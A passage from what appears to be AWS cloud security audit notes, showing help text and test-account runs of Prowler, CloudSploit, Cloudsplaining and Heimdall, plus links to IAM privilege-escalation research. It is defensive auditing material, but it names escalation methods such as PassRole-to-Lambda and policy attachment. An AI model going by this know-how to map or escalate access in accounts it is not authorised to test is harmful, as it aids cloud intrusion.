                       [--compliance {aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} [{aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} ...]]
                       [--categories CATEGORIES [CATEGORIES ...]] [-x [CHECKS_FOLDER]] [-e EXCLUDED_CHECKS [EXCLUDED_CHECKS ...]] [--excluded-services EXCLUDED_SERVICES [EXCLUDED_SERVICES ...]] [-l |
                       --list-checks-json | --list-services | --list-compliance |
                       --list-compliance-requirements {aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} [{aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} ...] |
                       --list-categories] [--config-file [CONFIG_FILE]] [-p [PROFILE]] [-R [ROLE]] [--sts-endpoint-region [STS_ENDPOINT_REGION]] [--mfa] [-T [SESSION_DURATION]] [-I [EXTERNAL_ID]]
                       [-f {il-central-1,ap-east-1,eu-west-2,ca-central-1,us-west-1,us-east-2,eu-south-1,ap-southeast-3,us-gov-west-1,ap-southeast-1,ap-south-2,eu-central-1,eu-south-2,eu-west-3,eu-central-2,me-central-1,me-south-1,ap-southeast-2,af-south-1,eu-north-1,sa-east-1,cn-northwest-1,ap-southeast-4,ap-northeast-1,ap-northeast-3,us-west-2,ap-northeast-2,ap-south-1,us-east-1,cn-north-1,us-gov-east-1,eu-west-1} [{il-central-1,ap-east-1,eu-west-2,ca-central-1,us-west-1,us-east-2,eu-south-1,ap-southeast-3,us-gov-west-1,ap-southeast-1,ap-south-2,eu-central-1,eu-south-2,eu-west-3,eu-central-2,me-central-1,me-south-1,ap-southeast-2,af-south-1,eu-north-1,sa-east-1,cn-northwest-1,ap-southeast-4,ap-northeast-1,ap-northeast-3,us-west-2,ap-northeast-2,ap-south-1,us-east-1,cn-north-1,us-gov-east-1,eu-west-1} ...]]
                       [-O [ORGANIZATIONS_ROLE]] [-S] [--skip-sh-update] [-i] [-B [OUTPUT_BUCKET] | -D [OUTPUT_BUCKET_NO_ASSUME]] [-N [SHODAN]] [-w [ALLOWLIST_FILE]]
                       [--resource-tags RESOURCE_TAGS [RESOURCE_TAGS ...] | --resource-arn RESOURCE_ARN [RESOURCE_ARN ...]] [--aws-retries-max-attempts [AWS_RETRIES_MAX_ATTEMPTS]] [--ignore-unused-services]
    
    options:
      -h, --help            show this help message and exit
    
    Outputs:
      -q, --quiet           Store or send only Prowler failed findings
      -M, --output-modes {csv,json,json-asff,html,json-ocsf} [{csv,json,json-asff,html,json-ocsf} ...]
                            Output modes, by default csv, html and json
      -F, --output-filename [OUTPUT_FILENAME]
                            Custom output report name without the file extension, if not specified will use default output/prowler-output-ACCOUNT_NUM-OUTPUT_DATE.format
      -o, --output-directory [OUTPUT_DIRECTORY]
                            Custom output directory, by default the folder where Prowler is stored
      --verbose             Display detailed information about findings
      -z, --ignore-exit-code-3
                            Failed checks do not trigger exit code 3
      -b, --no-banner       Hide Prowler banner
      --slack               Send a summary of the execution with a Slack APP in your channel. Environment variables SLACK_API_TOKEN and SLACK_CHANNEL_ID are required (see more in
                            https://docs.prowler.cloud/en/latest/tutorials/integrations/#slack).
      --unix-timestamp      Set the output timestamp format as unix timestamps instead of iso format timestamps (default mode).
    
    Logging:
      --log-level {DEBUG,INFO,WARNING,ERROR,CRITICAL}
                            Select Log Level
      --log-file [LOG_FILE]
                            Set log file name
      --only-logs           Print only Prowler logs by the stdout. This option sets --no-banner.
    
    Specify checks/services to run:
      -c, --checks CHECKS [CHECKS ...]
                            List of checks to be executed.
      -C, --checks-file [CHECKS_FILE]
                            JSON file containing the checks to be executed. See config/checklist_example.json
      -s, --services SERVICES [SERVICES ...]
                            List of services to be executed.
      --severity {informational,low,medium,high,critical} [{informational,low,medium,high,critical} ...]
                            List of severities to be executed [informational, low, medium, high, critical]
      --compliance {aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} [{aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} ...]
                            Compliance Framework to check against for. The format should be the following: framework_version_provider (e.g.: ens_rd2022_aws)
      --categories CATEGORIES [CATEGORIES ...]
                            List of categories to be executed.
      -x, --checks-folder [CHECKS_FOLDER]
                            Specify external directory with custom checks (each check must have a folder with the required files, see more in https://docs.prowler.cloud/en/latest/tutorials/misc/#custom-checks).
    
    Exclude checks/services to run:
      -e, --excluded-checks EXCLUDED_CHECKS [EXCLUDED_CHECKS ...]
                            Checks to exclude
      --excluded-services EXCLUDED_SERVICES [EXCLUDED_SERVICES ...]
                            Services to exclude
    
    List checks/services/categories/compliance-framework checks:
      -l, --list-checks     List checks
      --list-checks-json    Output a list of checks in json for use with --checks-file
      --list-services       List services
      --list-compliance     List compliance frameworks
      --list-compliance-requirements {aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} [{aws_well_architected_framework_reliability_pillar_aws,cisa_aws,fedramp_low_revision_4_aws,pci_3.2.1_aws,gdpr_aws,aws_audit_manager_control_tower_guardrails_aws,nist_800_171_revision_2_aws,ffiec_aws,iso27001_2013_aws,gxp_21_cfr_part_11_aws,cis_1.5_aws,ens_rd2022_aws,aws_well_architected_framework_security_pillar_aws,nist_800_53_revision_4_aws,mitre_attack_aws,aws_foundational_security_best_practices_aws,gxp_eu_annex_11_aws,nist_csf_1.1_aws,rbi_cyber_security_framework_aws,nist_800_53_revision_5_aws,soc2_aws,hipaa_aws,cis_2.0_aws,cis_1.4_aws,fedramp_moderate_revision_4_aws,cis_2.0_gcp} ...]
                            List compliance requirements for a given compliance framework
      --list-categories     List the available check's categories
    
    Configuration:
      --config-file [CONFIG_FILE]
                            Set configuration file path
    
    Authentication Modes:
      -p, --profile [PROFILE]
                            AWS profile to launch prowler with
      -R, --role [ROLE]     ARN of the role to be assumed
      --sts-endpoint-region [STS_ENDPOINT_REGION]
                            Specify the AWS STS endpoint region to use. Read more at https://docs.aws.amazon.com/IAM/latest/UserGuide/id_credentials_temp_enable-regions.html
      --mfa                 IAM entity enforces MFA so you need to input the MFA ARN and the TOTP
      -T, --session-duration [SESSION_DURATION]
                            Assumed role session duration in seconds, must be between 900 and 43200. Default: 3600
      -I, --external-id [EXTERNAL_ID]
                            External ID to be passed when assuming role
    
    AWS Regions:
      -f, --region, --filter-region {il-central-1,ap-east-1,eu-west-2,ca-central-1,us-west-1,us-east-2,eu-south-1,ap-southeast-3,us-gov-west-1,ap-southeast-1,ap-south-2,eu-central-1,eu-south-2,eu-west-3,eu-central-2,me-central-1,me-south-1,ap-southeast-2,af-south-1,eu-north-1,sa-east-1,cn-northwest-1,ap-southeast-4,ap-northeast-1,ap-northeast-3,us-west-2,ap-northeast-2,ap-south-1,us-east-1,cn-north-1,us-gov-east-1,eu-west-1} [{il-central-1,ap-east-1,eu-west-2,ca-central-1,us-west-1,us-east-2,eu-south-1,ap-southeast-3,us-gov-west-1,ap-southeast-1,ap-south-2,eu-central-1,eu-south-2,eu-west-3,eu-central-2,me-central-1,me-south-1,ap-southeast-2,af-south-1,eu-north-1,sa-east-1,cn-northwest-1,ap-southeast-4,ap-northeast-1,ap-northeast-3,us-west-2,ap-northeast-2,ap-south-1,us-east-1,cn-north-1,us-gov-east-1,eu-west-1} ...]
                            AWS region names to run Prowler against
    
    AWS Organizations:
      -O, --organizations-role [ORGANIZATIONS_ROLE]
                            Specify AWS Organizations management role ARN to be assumed, to get Organization metadata
    
    AWS Security Hub:
      -S, --security-hub    Send check output to AWS Security Hub
      --skip-sh-update      Skip updating previous findings of Prowler in Security Hub
    
    Quick Inventory:
      -i, --quick-inventory
                            Run Prowler Quick Inventory. The inventory will be stored in an output csv by default
    
    AWS Outputs to S3:
      -B, --output-bucket [OUTPUT_BUCKET]
                            Custom output bucket, requires -M <mode> and it can work also with -o flag.
      -D, --output-bucket-no-assume [OUTPUT_BUCKET_NO_ASSUME]
                            Same as -B but do not use the assumed role credentials to put objects to the bucket, instead uses the initial credentials.
    
    3rd Party Integrations:
      -N, --shodan [SHODAN]
                            Shodan API key used by check ec2_elastic_ip_shodan.
    
    Allowlist:
      -w, --allowlist-file [ALLOWLIST_FILE]
                            Path for allowlist yaml file. See example prowler/config/aws_allowlist.yaml for reference and format. It also accepts AWS DynamoDB Table or Lambda ARNs or S3 URIs, see more in
                            https://docs.prowler.cloud/en/latest/tutorials/allowlist/
    
    AWS Based Scans:
      --resource-tags RESOURCE_TAGS [RESOURCE_TAGS ...]
                            Scan only resources with specific AWS Tags (Key=Value), e.g., Environment=dev Project=prowler
      --resource-arn RESOURCE_ARN [RESOURCE_ARN ...]
                            Scan only resources with specific AWS Resource ARNs, e.g., arn:aws:iam::012345678910:user/test arn:aws:ec2:us-east-1:123456789012:vpc/vpc-12345678
    
    Boto3 Config:
      --aws-retries-max-attempts [AWS_RETRIES_MAX_ATTEMPTS]
                            Set the maximum attemps for the Boto3 standard retrier config (Default: 3)
    
    Ignore Unused Services:
      --ignore-unused-services
                            Ignore findings in unused services
    ```
    ```
    ---------------------------------
    PoC in my AWS test environment
    ---------------------------------
    
    ┌──(venv2)─(kali㉿kali)-[~/Documents/Tools/Prowler]
    └─$ AWS_ACCESS_KEY_ID=AKIAXXXXXXXXXX \
    AWS_SECRET_ACCESS_KEY=YYYYYYYYYYYYYY \
    prowler aws -o reports/ -M json html csv                
                             _
     _ __  _ __ _____      _| | ___ _ __
    | '_ \| '__/ _ \ \ /\ / / |/ _ \ '__|
    | |_) | | | (_) \ V  V /| |  __/ |
    | .__/|_|  \___/ \_/\_/ |_|\___|_|v3.11.3
    |_| the handy cloud security tool
    
    Date: 2026-01-03 22:56:19
    
    This report is being generated using credentials below:
    
    AWS-CLI Profile: [default] AWS Filter Region: [all]
    AWS Account: [489XXXXXXXX UserId: [AKIAXXXXXXXXXX]
    Caller Identity ARN: [arn:aws:iam::48XXXXXXXXXX:user/Auditor]
    
    Executing 301 checks, please wait...
    
    Something went wrong in iam_avoid_root_usage, please use --log-level ERROR
    Something went wrong in iam_rotate_access_key_90_days, please use --log-level ERROR
    Something went wrong in iam_user_accesskey_unused, please use --log-level ERROR
    -> Scan completed! |▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉▉| 301/301 [100%] in 2:50.4 
    
    Overview Results:
    ╭─────────────────────┬─────────────────────╮
    │ 48.78% (421) Failed │ 50.75% (438) Passed │
    ╰─────────────────────┴─────────────────────╯
    
    Account 4899XXXXXX Scan Results (severity columns are for fails only):
    ╭────────────┬───────────────────┬───────────┬────────────┬────────┬──────────┬───────╮
    │ Provider   │ Service           │ Status    │   Critical │   High │   Medium │   Low │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ accessanalyzer    │ FAIL (17) │          0 │      0 │        0 │    17 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ account           │ FAIL (1)  │          0 │      0 │        1 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ athena            │ FAIL (34) │          0 │      0 │       34 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ backup            │ FAIL (1)  │          0 │      0 │        0 │     1 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ cloudtrail        │ FAIL (20) │          0 │     17 │        0 │     3 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ cloudwatch        │ FAIL (15) │          0 │      0 │       15 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ config            │ FAIL (17) │          0 │      0 │       17 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ ec2               │ FAIL (95) │          0 │     19 │       74 │     2 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ emr               │ PASS (17) │          0 │      0 │        0 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ glue              │ FAIL (34) │          0 │      0 │       34 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ guardduty         │ FAIL (17) │          0 │      0 │       17 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ iam               │ FAIL (22) │          1 │      3 │        9 │     9 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ inspector2        │ FAIL (17) │          0 │      0 │       17 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ network-firewall  │ FAIL (17) │          0 │      0 │       17 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ organizations     │ FAIL (3)  │          0 │      0 │        2 │     1 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ resourceexplorer2 │ FAIL (1)  │          0 │      0 │        0 │     1 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ s3                │ FAIL (1)  │          0 │      1 │        0 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ securityhub       │ FAIL (17) │          0 │      0 │       17 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ ssm               │ FAIL (1)  │          0 │      0 │        0 │     1 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ trustedadvisor    │ PASS (1)  │          0 │      0 │        0 │     0 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ support           │ FAIL (1)  │          0 │      0 │        0 │     1 │
    ├────────────┼───────────────────┼───────────┼────────────┼────────┼──────────┼───────┤
    │ aws        │ vpc               │ FAIL (90) │          0 │      0 │       90 │     0 │
    ╰────────────┴───────────────────┴───────────┴────────────┴────────┴──────────┴───────╯
    * You only see here those services that contains resources.
    
    Detailed results are in:
     - HTML: reports//prowler-output-489XXXXXXXX-20260103225619.html
     - CSV: reports//prowler-output-489XXXXXXXX-20260103225619.csv
     - JSON: reports//prowler-output-489XXXXXXXX-20260103225619.json
                                                                    
    ```

- AUDIT TOOL N°3 - [CLOUDSPLOIT](https://github.com/aquasecurity/cloudsploit) 
  - It is an open-source project designed to allow detection of security risks in cloud infrastructure accounts, including: Amazon Web Services (AWS), Microsoft Azure, Google Cloud Platform (GCP), Oracle Cloud Infrastructure (OCI), and GitHub. These scripts are designed to return a series of potential misconfigurations and security risks.
    ```
    -------------
    Using Docker
    -------------
    $ git clone https://github.com/aquasecurity/cloudsploit.git
    $ cd cloudsploit
    $ docker build . -t cloudsploit:0.0.1 
  
    ┌──(auditor㉿kali)-[~/…/Tools/Cloud-AWS/CloudSploit/cloudsploit]
    └─$ docker run cloudsploit:0.0.1                          
    
       _____ _                 _  _____       _       _ _   
      / ____| |               | |/ ____|     | |     (_) |  
     | |    | | ___  _   _  __| | (___  _ __ | | ___  _| |_ 
     | |    | |/ _ \| | | |/ _` |\___ \| '_ \| |/ _ \| | __|
     | |____| | (_) | |_| | (_| |____) | |_) | | (_) | | |_ 
      \_____|_|\___/ \__,_|\__,_|_____/| .__/|_|\___/|_|\__|
                                       | |                  
                                       |_|                  
    
      CloudSploit by Aqua Security, Ltd.
      Cloud security auditing for AWS, Azure, GCP, Oracle, and GitHub
    
    usage: cloudsploit-scan [-h] [--config CONFIG]
                            [--compliance {hipaa,cis,cis1,cis2,pci}]
                            [--plugin PLUGIN] [--govcloud] [--china] [--csv CSV]
                            [--json JSON] [--junit JUNIT]
                            [--console {none,text,table}]
                            [--collection COLLECTION] [--ignore-ok] [--exit-code]
                            [--skip-paginate] [--suppress SUPPRESS]
                            [--remediate REMEDIATE]
                            [--cloud {aws,azure,github,google,oracle,alibaba}]
                            [--run-asl]
    
    optional arguments:
      -h, --help            show this help message and exit
      --config CONFIG       The path to a CloudSploit config file containing cloud
                            credentials. See config_example.js. If not provided,
                            logic will use default AWS credential chain and will
                            also override provided cloud
      --compliance {hipaa,cis,cis1,cis2,pci}
                            Compliance mode. Only return results applicable to the
                            selected program.
      --plugin PLUGIN       A specific plugin to run. If none provided, all
                            plugins will be run. Obtain from the exports.js file.
                            E.g. acmValidation
      --govcloud            AWS only. Enables GovCloud mode.
      --china               AWS only. Enables AWS China mode.
      --csv CSV             Output: CSV file
      --json JSON           Output: JSON file
      --junit JUNIT         Output: Junit file
      --console {none,text,table}
                            Console output format. Default: table
      --collection COLLECTION
                            Output: full collection JSON as file
      --ignore-ok           Ignore passing (OK) results
      --exit-code           Exits with a non-zero status code if non-passing
                            results are found
      --skip-paginate       AWS only. Skips pagination (for debugging).
      --suppress SUPPRESS   Suppress results matching the provided Regex. Format:
                            pluginId:region:resourceId
      --remediate REMEDIATE
                            Run remediation the provided plugin
      --cloud {aws,azure,github,google,oracle,alibaba}
                            The name of cloud to run plugins for. If not provided,
                            logic will assume cloud from config.js file based on
                            provided credentials
      --run-asl             When set, it will execute custom plugins.
    ```
    ```
    ------------------
    Example of command
    ------------------
    $ docker run --rm -e AWS_ACCESS_KEY_ID=XXXXX -e AWS_SECRET_ACCESS_KEY=YYYYYYY cloudsploit:0.0.1 --cloud aws 
    ```

- AUDIT TOOL N°4 - [CLOUDSPLAINING](https://github.com/salesforce/cloudsplaining)
  - Cloudsplaining is an AWS IAM Security Assessment tool that identifies violations of least privilege and generates a risk-prioritized report.

    ```
    --------------------
    Install using PIP3
    --------------------
    $ virtualenv -p python3 venv2
    $ source venv2/bin/activate
    $ pip3 install --user cloudsplaining
    ```
    ```
    ------------------------------------------------------
    Example of commands -  Scanning an entire AWS Account
    ------------------------------------------------------
    - You must have AWS credentials configured that can be used by the CLI.
    - You must have the privileges to run iam:GetAccountAuthorizationDetails.
      The arn:aws:iam::aws:policy/SecurityAudit policy includes this, as do many others that allow Read access to the IAM Service.
  
    Step 1. Downloading account authorization Details
    $ cloudsplaining download                      #If you use environment variables 
    $ cloudsplaining download --profile myprofile  #With a profile (~/.aws/credentials)
  
    Step 2. Create exclusions file
    cloudsplaining create-exclusions-file          #Follow instructions from the Github project 
    
    Step 3. Scanning the authorization details file
    $ cloudsplaining scan --exclusions-file exclusions.yml --input-file examples/files/example.json --output examples/files/
    -> It will create an HTML report and a JSON report.
    ```

  
#### 2.4. CHECK FOR KNOWN PRIVESC ATTACK VECTORS IN AWS
  
- Usefull resources:
  - https://github.com/RhinoSecurityLabs/AWS-IAM-Privilege-Escalation
  - https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/
  - https://bishopfox.com/blog/5-privesc-attack-vectors-in-aws
  - https://bishopfox.com/blog/privilege-escalation-in-aws

#### 2.4.1 Discover privilege escalation paths across 10+ AWS services with the tool 'Heimdall'

- [HEIMDALL](https://github.com/DenizParlak/heimdall) 
  - Heimdall is an AWS security scanner that discovers privilege escalation paths attackers could exploit to gain admin access.
  - AWS Attack Path Scanner:
    - 50+ IAM privilege escalation patterns detected
    - 85+ attack chain patterns with MITRE ATT&CK mapping
    - 10 AWS services analyzed for cross-service escalation (EC2, RDS, S3, Lambda, KMS, Secrets Manager, STS, SNS, SQS, DynamoDB)
    - Low false-positive rate - tested on production accounts with 50+ roles
    - One command to assess your entire security posture
    ```
    ----------------
    Install via PIP
    ----------------
    $ virtualenv -p python3 venv2
    $ source venv2/bin/activate
    $ pip install -e .
    $ heimdall --help
    ```
    ```
    -----
    Help 
    -----
    
    ┌──(venv2)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/heimdall-main]
    └─$ heimdall --help
    Usage: heimdall [OPTIONS] COMMAND [ARGS]...
    
      ⚔️  HEIMDALL - AWS IAM Attack Path Finder
    
      The Bifröst Guardian watches over your AWS realm, detecting privilege escalation paths before attackers can exploit them.
    
      Quick Start:
        heimdall iam scan                    # Scan your AWS account
        heimdall iam detect-privesc          # Find privilege escalation paths
        heimdall iam attack-chain            # Analyze attack chains
        heimdall iam summary -g scan.json    # View security summary
    
      Documentation:
        https://github.com/DenizParlak/Heimdall
    
    Options:
      -v, --version  Show version and exit
      --help         Show this message and exit.
    
    Commands:
      aws          AWS configuration and utility commands.
      completion   Generate shell completion scripts.
      dashboard    🎯 Security Dashboard - Complete posture overview in one...
      doctor       Check system health and dependencies.
      iam          IAM security analysis commands.
      pr-simulate  Simulate security impact of infrastructure changes...
      quickstart   Interactive quick start guide for new users.
      terraform    Terraform security analysis commands.
      version      Show detailed version and system information.
    ```
    ```
    ---------------------------------
    PoC in my AWS test environment
    ---------------------------------
    
    ┌──(venv2)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/heimdall-main]
    └─$ heimdall iam scan --summary
    
    🔍 Heimdall IAM Scanner
    
    Using AWS profile: default
    ✓ Scanned 5 IAM roles
    ✓ Scanned 3 IAM users
    ✓ Found 5 assume-role relationships
    ✓ Identified 1 privilege escalation paths
    ✓ Exported to heimdall-graph.json
    
    Summary:
      Roles: 5
      Users: 3
      Service principals: 2
      Federated principals: 0
      Relationships: 5
      Human→Role paths: 0
      Risky paths: 1 (Critical: 1, High: 0)
  
    ****************************************************************************
  
    ┌──(venv2)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/heimdall-main]
    └─$ heimdall dashboard
    
    ╭────────────────────────────────────────────╮
    │ 🛡️  Heimdall Security Dashboard            │
    │ Complete AWS IAM security posture overview │
    ╰────────────────────────────────────────────╯
    
    ╭───────────────────────────────────────────────────────── ☁️  AWS Account ─────────────────────────────────────────────────────────╮
    │   Account ID    489XXXXXXXXX                                                                                                      │
    │   Region        us-east-2                                                                                                         │
    │   Profile       default                                                                                                           │
    │   Identity      Auditor                                                                                                           │
    ╰───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
    
    ╭──────────────────────────────────────────────────────── 👥 IAM Statistics ────────────────────────────────────────────────────────╮
    │   🎭 IAM Roles                        5    (0 admin-like)                                                                         │
    │   👤 IAM Users                        3                                                                                           │
    │   ⚙️  Service Roles                   0                                                                                           │
    ╰───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
    
    ╭─────────────────────────────────────────────── ⚠️  Privilege Escalation (59 total) ───────────────────────────────────────────────╮
    │  🔴 CRITICAL                 30  ████████████░░░░░░░░░░░░░                                                                        │
    │  🟠 HIGH                     15  ██████░░░░░░░░░░░░░░░░░░░                                                                        │
    │  🟡 MEDIUM                   12  █████░░░░░░░░░░░░░░░░░░░░                                                                        │
    │  🟢 LOW                       2  █░░░░░░░░░░░░░░░░░░░░░░░░                                                                        │
    │                                                                                                                                   │
    │  Top Methods:                                                                                                                     │
    │    • passrole_ec2             2                                                                                                   │
    │    • ec2_user_data            2                                                                                                   │
    │    •                          2                                                                                                   │
    │  ec2_imds_credentia                                                                                                               │
    ╰───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
    
    ╭──────────────────────────────────────────────────── 🔗 Cross-Service Analysis ────────────────────────────────────────────────────╮
    │   🔗 Attack Chains             9                                                                                                  │
    │   🎯 Findings                  9                                                                                                  │
    │   📦 Services Scanned          5                                                                                                  │
    │                                                                                                                                   │
    │   🔴 Critical Chains           8                                                                                                  │
    │   🟠 High Chains               1                                                                                                  │
    ╰───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
    
    ╭─────────────────────────────────────────────────────── 💡 Recommendations ────────────────────────────────────────────────────────╮
    │  🔴 30 Critical Privilege Escalation Paths                                                                                        │
    │     Top methods: put_user_policy, passrole_lambda, attach_user_policy                                                             │
    │     → Review and restrict permissions immediately                                                                                 │
    │                                                                                                                                   │
    │  🟠 15 High-Risk Escalation Paths                                                                                                 │
    │     Principals can escalate privileges through policy manipulation                                                                │
    │     → Implement least-privilege policies                                                                                          │
    │                                                                                                                                   │
    ╰───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
    
    ────────────────────────────────────────────────────────────
      Risk Score: ██████████ HIGH RISK (100/100)
      Scan Duration: 21.5s
    ────────────────────────────────────────────────────────────
    
    Next steps:
      heimdall iam detect-privesc     Full analysis
      heimdall iam cross-service      Cross-service chains
      heimdall iam tui                Interactive explorer
  
    ****************************************************************************
    
    ┌──(venv2)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/heimdall-main]
    └─$ heimdall iam cross-service
    
    ╭─────────────────────────────────────────────╮
    │ Cross-Service Privilege Escalation Analysis │
    │ Analyzing 10 AWS services for attack paths  │
    ╰─────────────────────────────────────────────╯
    
    ✓ Account: 489XXXXXXXX
    ✓ Region: us-east-2
    
    Scanning IAM principals...
    ✓ Services: s3, lambda, kms, sts, secretsmanager, ec2, sns, sqs, dynamodb, rds
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    📊 Scan Summary
      Duration: 11.6s
      Principals: 6
      Resources: S3: 0, Lambda: 0, KMS: 0, STS: 3, Secrets: 0, EC2: 1, SNS: 0, SQS: 0, DynamoDB: 0, RDS: 0
      Policies: 0 | Chains: 9
    
    🎯 Findings by Severity
      🔴 CRITICAL: 8
      🟠 HIGH: 1
    
